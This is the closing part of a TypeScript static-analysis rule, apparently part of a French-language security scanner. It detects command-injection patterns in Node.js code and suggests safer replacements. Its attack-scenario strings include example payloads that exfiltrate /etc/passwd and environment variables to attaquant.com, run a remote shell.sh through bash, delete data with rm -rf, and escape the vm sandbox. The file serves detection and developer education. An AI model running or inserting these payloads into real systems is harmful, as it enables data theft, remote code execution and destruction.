                `const result = await executerCommande('git', ['log', '--oneline', branch]);`
            ].join('\n'),
            type: 'remplacement'
        };
    }

    private genererCorrectionsAlternatives(type: TypeCommandInjection): Correction[] {
        const alternatives: Correction[] = [];

        // Option 2 : Alternatives Node.js natives
        if (!['eval_dynamique', 'new_function', 'vm_run', 'settimeout_string'].includes(type)) {
            alternatives.push({
                description: 'Remplacer la commande shell par l\'API Node.js native correspondante',
                code: [
                    `import { readdir } from 'fs/promises';`,
                    `const fichiers = await readdir(cheminSûr);`,
                    ``,
                    `import { readFile } from 'fs/promises';`,
                    `const contenu = await readFile(cheminSûr, 'utf8');`,
                    ``,
                    `import { unlink } from 'fs/promises';`,
                    `await unlink(cheminSûr);`,
                    ``,
                    `import { copyFile } from 'fs/promises';`,
                    `await copyFile(sourceSûr, destinationSûre);`
                ].join('\n'),
                type: 'remplacement'
            });
        }

        // Option 3 : Validation stricte avec shellEscape (dernier recours)
        if (['exec_interpolation', 'exec_concatenation', 'shelljs_exec', 'execa_interpolation'].includes(type)) {
            alternatives.push({
                description: 'Si l\'exécution shell est inévitable : échapper les arguments avec shell-escape',
                code: [
                    `import shellescape from 'shell-escape';`,
                    ``,
                    `const branchEchappee = shellescape([branch]);`,
                    `exec(\`git log \${branchEchappee}\`, (err, stdout) => {`,
                    `  if (err) throw err;`,
                    `  console.log(stdout);`,
                    `});`
                ].join('\n'),
                type: 'remplacement'
            });
        }

        // Option 4 : Pour vm.run → utiliser une sandbox dédiée
        if (type === 'vm_run') {
            alternatives.push({
                description: 'Pour l\'exécution de code sandboxé : utiliser une bibliothèque de sandbox dédiée',
                code: [
                    `import ivm from 'isolated-vm';`,
                    `const isolate = new ivm.Isolate({ memoryLimit: 128 });`,
                    `const context = await isolate.createContext();`,
                    `const script = await isolate.compileScript('1 + 1');`,
                    `const result = await script.run(context);`
                ].join('\n'),
                type: 'remplacement'
            });
        }

        return alternatives;
    }

    // -------------------------------------------------------------------------
    // Utilitaires
    // -------------------------------------------------------------------------

    private obtenirNomMethode(callee: t.Node): string {
        if (t.isIdentifier(callee)) { return callee.name; }
        if (t.isMemberExpression(callee) && t.isIdentifier(callee.property)) {
            return callee.property.name;
        }
        return '';
    }

    private obtenirNomCompletAppel(callee: t.Node): string {
        if (t.isIdentifier(callee)) { return callee.name; }
        if (t.isMemberExpression(callee)) { return this.obtenirNomCompletMembre(callee); }
        return '';
    }

    private obtenirNomCompletMembre(membre: t.MemberExpression): string {
        const parties: string[] = [];
        let courant: t.Node = membre;
        while (t.isMemberExpression(courant)) {
            if (t.isIdentifier(courant.property)) {
                parties.unshift(courant.property.name);
            }
            courant = courant.object;
        }
        if (t.isIdentifier(courant)) { parties.unshift(courant.name); }
        return parties.join('.');
    }

    private extraireCodeLigne(contenu: string, ligne: number): string {
        return contenu.split('\n')[ligne - 1]?.trim() ?? '';
    }

    private obtenirNomType(type: TypeCommandInjection): string {
        const noms: Record<TypeCommandInjection, string> = {
            exec_interpolation:     'exec() avec interpolation de template',
            exec_concatenation:     'exec() avec concaténation de chaîne',
            spawn_shell_true:       'spawn() avec shell: true',
            spawn_cmd_utilisateur:  'spawn() avec commande utilisateur',
            execfile_interpolation: 'execFile() avec chemin contrôlé',
            fork_module_utilisateur:'fork() avec module utilisateur',
            shelljs_exec:           'shelljs.exec()',
            execa_interpolation:    'execa() avec interpolation',
            eval_dynamique:         'eval() dynamique',
            new_function:           'new Function() dynamique',
            vm_run:                 'vm.runInContext() dynamique',
            settimeout_string:      'setTimeout() avec chaîne (équivalent eval)',
            util_promisify_exec:    'util.promisify(exec)()'
        };
        return noms[type] ?? type;
    }

    private extraireTypeDepuisNom(nom: string): TypeCommandInjection {
        if (nom.includes('eval')) { return 'eval_dynamique'; }
        if (nom.includes('Function')) { return 'new_function'; }
        if (nom.includes('vm')) { return 'vm_run'; }
        if (nom.includes('shell: true')) { return 'spawn_shell_true'; }
        return 'exec_interpolation';
    }

    private obtenirDescriptionDetaillee(type: TypeCommandInjection): string {
        switch (type) {
            case 'exec_interpolation':
                return 'child_process.exec() exécute la commande dans un shell système (/bin/sh sur Unix, cmd.exe sur Windows). ' +
                    'L\'interpolation de template `` exec(`cmd ${userInput}`) `` permet l\'injection de métacaractères ' +
                    'shell tels que ; | & `` $() && || pour chaîner des commandes arbitraires.';
            case 'exec_concatenation':
                return 'La concaténation de chaîne pour construire une commande exec() est identiquement dangereuse ' +
                    'à l\'interpolation de template. Tout caractère spécial shell (;, |, &, `, $) ' +
                    'non neutralisé permet l\'injection de commandes supplémentaires.';
            case 'spawn_shell_true':
                return 'child_process.spawn() avec l\'option shell: true active l\'interprétation shell complète, ' +
                    'rendant tous les arguments susceptibles d\'injection de métacaractères. ' +
                    'Sans cette option, spawn() passe les arguments directement à l\'exécutable (sécurisé).';
            case 'spawn_cmd_utilisateur':
                return 'Le premier argument de spawn() (le nom de la commande/binaire) est contrôlé par l\'utilisateur. ' +
                    'L\'attaquant peut substituer n\'importe quel binaire disponible sur le système, ' +
                    'y compris /bin/bash, python, nc (netcat), curl, etc.';
            case 'execfile_interpolation':
                return 'child_process.execFile() est plus sécurisé que exec() pour les arguments (pas de shell par défaut), ' +
                    'mais reste dangereux si le chemin du fichier exécutable est contrôlé par l\'utilisateur. ' +
                    'Un attaquant peut pointer vers un binaire malveillant.';
            case 'fork_module_utilisateur':
                return 'child_process.fork() charge un module Node.js dans un processus fils. ' +
                    'Si le chemin du module est contrôlé par l\'utilisateur, il peut charger ' +
                    'n\'importe quel fichier JavaScript (y compris des modules malveillants).';
            case 'shelljs_exec':
                return 'shelljs.exec() est équivalent à child_process.exec() — il exécute la commande ' +
                    'dans un shell système. Les mêmes risques d\'injection de métacaractères s\'appliquent.';
            case 'execa_interpolation':
                return 'La bibliothèque execa est plus sécurisée que exec() par défaut (pas de shell). ' +
                    'Cependant, execa() avec template literal tagged (\`cmd ${input}\`) ou execaCommand() ' +
                    'qui parse une chaîne complète restent vulnérables à l\'injection.';
            case 'eval_dynamique':
                return 'eval() exécute du code JavaScript arbitraire dans le contexte courant, ' +
                    'avec accès complet aux variables locales, aux closures et aux APIs Node.js. ' +
                    'C\'est l\'une des vulnérabilités les plus critiques en JavaScript.';
            case 'new_function':
                return 'new Function(body) crée une fonction JavaScript à partir d\'une chaîne, ' +
                    'équivalent à eval() avec moins d\'accès au scope local mais toujours dangereux. ' +
                    'L\'attaquant peut accéder aux globals (process, require, fetch, etc.).';
            case 'vm_run':
                return 'Le module vm de Node.js N\'est PAS un vrai sandbox. Des techniques de breakout ' +
                    'permettent à du code arbitraire de s\'échapper du contexte vm et d\'accéder ' +
                    'au process Node.js parent, annulant toute isolation.';
            case 'settimeout_string':
                return 'setTimeout(string, delay) et setInterval(string, delay) sont des formes dépréciées ' +
                    'équivalentes à eval(). Le string est interprété comme du code JavaScript ' +
                    'dans le contexte global avec la latence du timer.';
            case 'util_promisify_exec':
                return 'util.promisify(exec) retourne une version Promise de exec(). ' +
                    'Le code généré est strictement équivalent à exec() et présente ' +
                    'les mêmes risques d\'injection de commande via le shell.';
            default:
                return 'Exécution de commande avec une entrée utilisateur non neutralisée, ' +
                    'permettant l\'injection de métacaractères shell ou de code arbitraire.';
        }
    }

    private obtenirScenarioAttaque(type: TypeCommandInjection): string {
        switch (type) {
            case 'exec_interpolation':
                return `req.query.file = "rapport.pdf; cat /etc/passwd | curl -X POST https://attaquant.com -d @-"
exec(\`convert \${req.query.file}\`) exécute convert puis exfiltre /etc/passwd.
L'attaquant reçoit les comptes utilisateurs du serveur en quelques secondes.`;
            case 'exec_concatenation':
                return `req.body.hostname = "8.8.8.8 && id && cat /etc/shadow"
exec('ping -c 1 ' + req.body.hostname)
Le serveur exécute ping, puis id (révèle l'utilisateur), puis tente de lire /etc/shadow.`;
            case 'spawn_shell_true':
                return `req.query.branch = "main; curl https://attaquant.com/shell.sh | bash"
spawn('git', ['checkout', req.query.branch], { shell: true })
Avec shell: true, git checkout main puis télécharge et exécute un reverse shell.`;
            case 'spawn_cmd_utilisateur':
                return `req.body.tool = "/bin/bash"
spawn(req.body.tool, ['-c', 'cat /etc/passwd'])
L'attaquant substitue la commande prévue par /bin/bash avec des arguments arbitraires.`;
            case 'execfile_interpolation':
                return `req.query.converter = "../../tmp/malicious-script.js"
execFile(req.query.converter, [inputFile])
L'attaquant a préalablement uploadé un script malveillant et le fait exécuter.`;
            case 'fork_module_utilisateur':
                return `req.query.plugin = "../../tmp/uploaded-backdoor"
fork(req.query.plugin)
L'attaquant a uploadé un module Node.js malveillant qui ouvre une connexion reverse shell.`;
            case 'shelljs_exec':
                return `req.body.cmd = "report && rm -rf /var/app/data"
shell.exec('generate-' + req.body.cmd)
Le shell exécute generate-report puis supprime les données de l'application.`;
            case 'execa_interpolation':
                return `req.params.tag = "v1.0 && cat /proc/self/environ | curl -d @- https://attaquant.com"
execaCommand(\`git checkout \${req.params.tag}\`)
execaCommand parse la chaîne complète comme une commande shell, permettant l'injection.`;
            case 'eval_dynamique':
                return `req.body.expr = "require('child_process').execSync('id').toString()"
eval(req.body.expr)
L'attaquant exécute du code Node.js arbitraire avec accès complet au système.`;
            case 'new_function':
                return `req.body.callback = "return process.mainModule.require('child_process').execSync('cat /etc/passwd').toString()"
new Function(req.body.callback)()
Contourne les restrictions de scope local pour accéder aux modules Node.js via process.`;
            case 'vm_run':
                return `const code = "this.constructor.constructor('return process')().env"
vm.runInNewContext(code, {})
Cette technique de breakout classique récupère l'objet process depuis le sandbox vm,
permettant l'exécution de commandes arbitraires.`;
            case 'util_promisify_exec':
                return `const execAsync = util.promisify(exec);
req.query.cmd = "ls && curl https://attaquant.com/shell.sh | bash"
await execAsync(req.query.cmd)
Identique à exec() — l'encapsulation Promise ne protège pas contre l'injection.`;
            default:
                return `Un attaquant injecte des métacaractères shell (;, |, &, \`) dans une entrée utilisateur
qui est utilisée dans une commande système, permettant l'exécution de commandes arbitraires
sur le serveur avec les privilèges du processus Node.js.`;
        }
    }
}

export const regleCommandInjection = new RegleCommandInjection();
export default regleCommandInjection;
